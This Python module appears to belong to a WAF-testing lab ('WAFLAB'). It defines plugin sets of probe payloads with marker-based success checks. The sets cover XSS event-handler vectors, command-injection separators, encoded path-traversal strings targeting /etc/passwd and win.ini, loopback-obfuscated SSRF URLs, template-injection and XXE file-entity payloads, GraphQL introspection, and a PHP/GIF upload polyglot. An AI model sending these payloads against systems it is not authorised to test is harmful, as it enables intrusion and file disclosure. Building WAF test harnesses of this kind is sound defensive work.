from __future__ import annotations

from dataclasses import dataclass
from typing import Callable


@dataclass(frozen=True)
class ProbePayload:
    label: str
    value: str


@dataclass(frozen=True)
class VulnPlugin:
    key: str
    name: str
    payloads: tuple[ProbePayload, ...]
    success: Callable[[str, str], bool]


def _contains(text: str, marker: str) -> bool:
    return marker in text


def _xss_success(text: str, marker: str) -> bool:
    lowered = text.lower()
    executable_tag = any(
        fragment in lowered
        for fragment in ("<svg", "<img", "<details", "<script", "<video", "<audio")
    )
    return marker in text and executable_tag


def _traversal_success(text: str, marker: str) -> bool:
    return any(
        needle in text
        for needle in (
            "WAFLAB_TRAVERSAL_OK",
            "root:x:0:0:",
            "[fonts]",
            "[extensions]",
            "[drivers]",
        )
    )


def build_plugin(vuln: str, marker: str) -> VulnPlugin:
    xss_marker = f"WAFLAB_XSS_{marker}"
    cmd_marker = f"WAFLAB_CMD_{marker}"
    traversal_marker = "WAFLAB_TRAVERSAL_OK"

    plugins = {
        "xss": VulnPlugin(
            key="xss",
            name="反射型 XSS",
            payloads=(
                ProbePayload(
                    "svg-onload",
                    f"<svg/onload=alert('{xss_marker}')>",
                ),
                ProbePayload(
                    "img-onerror",
                    f"<img src=x onerror=alert('{xss_marker}')>",
                ),
                ProbePayload(
                    "details-ontoggle",
                    f"<details open ontoggle=alert('{xss_marker}')>",
                ),
                ProbePayload(
                    "video-onerror",
                    f"<video><source onerror=alert('{xss_marker}')>",
                ),
                ProbePayload(
                    "input-autofocus",
                    f"<input autofocus onfocus=alert('{xss_marker}')>",
                ),
                ProbePayload(
                    "math-href",
                    f"<math><a href=javascript:alert('{xss_marker}')>x</a></math>",
                ),
            ),
            success=lambda text, value: _xss_success(text, xss_marker),
        ),
        "cmd": VulnPlugin(
            key="cmd",
            name="受控命令注入 marker",
            payloads=(
                ProbePayload("semicolon", f";echo {cmd_marker};"),
                ProbePayload("pipeline", f"|echo {cmd_marker}"),
                ProbePayload("subshell", f"$(echo {cmd_marker})"),
                ProbePayload("windows-and", f"& echo {cmd_marker} &"),
            ),
            success=lambda text, value: _contains(text, cmd_marker),
        ),
        "traversal": VulnPlugin(
            key="traversal",
            name="路径穿越",
            payloads=(
                ProbePayload("linux-passwd-4", "../../../../etc/passwd"),
                ProbePayload("linux-passwd-6", "../../../../../../etc/passwd"),
                ProbePayload("windows-winini-4", "../../../../Windows/win.ini"),
                ProbePayload("windows-winini-8", "../../../../../../../../Windows/win.ini"),
                ProbePayload(
                    "windows-winini-12",
                    "../../../../../../../../../../../../Windows/win.ini",
                ),
                ProbePayload("plain", "../../secret.txt"),
                ProbePayload("dot-dot-slash", "..%2f..%2fsecret.txt"),
                ProbePayload("double-encoded", "..%252f..%252fsecret.txt"),
                ProbePayload("collapsed", "....//....//secret.txt"),
                ProbePayload("dot-encoded", "%2e%2e%2f%2e%2e%2fsecret.txt"),
                ProbePayload("backslash", "..%5c..%5csecret.txt"),
            ),
            success=lambda text, value: _traversal_success(text, traversal_marker),
        ),
        "ssrf": VulnPlugin(
            key="ssrf",
            name="受限 SSRF marker",
            payloads=(
                ProbePayload("loopback", "http://127.0.0.1:19080/health"),
                ProbePayload("decimal-ip", "http://2130706433:19080/health"),
                ProbePayload("octal-ip", "http://0177.0.0.1:19080/health"),
                ProbePayload("short-ip", "http://127.1:19080/health"),
                ProbePayload("hex-ip", "http://0x7f.0x0.0x0.0x1:19080/health"),
                ProbePayload("ipv4-mapped", "http://[::ffff:127.0.0.1]:19080/health"),
            ),
            success=lambda text, value: _contains(text, "WAFLAB_OK"),
        ),
        "ssti": VulnPlugin(
            key="ssti",
            name="服务端模板注入",
            payloads=(
                ProbePayload("jinja-twig", "{{7*7}}"),
                ProbePayload("freemarker-java", "${7*7}"),
                ProbePayload("erb-ruby", "<%= 7*7 %>"),
                ProbePayload("ruby-hash", "#{7*7}"),
            ),
            success=lambda text, value: _contains(text, "WAFLAB_SSTI_OK"),
        ),
        "xxe": VulnPlugin(
            key="xxe",
            name="XXE 外部实体",
            payloads=(
                ProbePayload(
                    "file-entity",
                    '<!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>',
                ),
                ProbePayload(
                    "windows-file-entity",
                    '<!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///C:/Windows/win.ini">]>',
                ),
                ProbePayload(
                    "parameter-entity",
                    '<!DOCTYPE root [<!ENTITY % p SYSTEM "file:///etc/passwd"> %p;]>',
                ),
            ),
            success=lambda text, value: _contains(text, "WAFLAB_XXE_OK"),
        ),
        "graphql": VulnPlugin(
            key="graphql",
            name="GraphQL 结构与 introspection",
            payloads=(
                ProbePayload(
                    "schema-introspection",
                    '{"query":"{ __schema { types { name } } }"}',
                ),
                ProbePayload("typename", '{"query":"{ __typename }"}'),
                ProbePayload(
                    "named-operation",
                    '{"operationName":"WafProbe","query":"query WafProbe { __typename }"}',
                ),
            ),
            success=lambda text, value: _contains(text, "WAFLAB_GRAPHQL_OK"),
        ),
        "upload": VulnPlugin(
            key="upload",
            name="Multipart 文件上传",
            payloads=tuple(
                ProbePayload(label, body)
                for label, body in _upload_bodies()
            ),
            success=lambda text, value: _contains(text, "WAFLAB_UPLOAD_OK"),
        ),
    }
    return plugins[vuln]


def _upload_bodies() -> list[tuple[str, str]]:
    boundary = "----WAFProbeUploadBoundary"
    return [
        (
            "php-marker",
            _multipart_body(
                boundary,
                "probe.php",
                "application/octet-stream",
                '<?php echo "WAFLAB_UPLOAD_OK"; ?>',
            ),
        ),
        (
            "gif-php-polyglot",
            _multipart_body(
                boundary,
                "probe.php",
                "image/gif",
                'GIF89a<?php echo "WAFLAB_UPLOAD_OK"; ?>',
            ),
        ),
        (
            "plain-marker",
            _multipart_body(boundary, "probe.txt", "text/plain", "WAFLAB_UPLOAD_OK"),
        ),
    ]


def _multipart_body(
    boundary: str,
    filename: str,
    content_type: str,
    content: str,
) -> str:
    return (
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="file"; filename="{filename}"\r\n'
        f"Content-Type: {content_type}\r\n\r\n"
        f"{content}\r\n"
        f"--{boundary}--\r\n"
    )
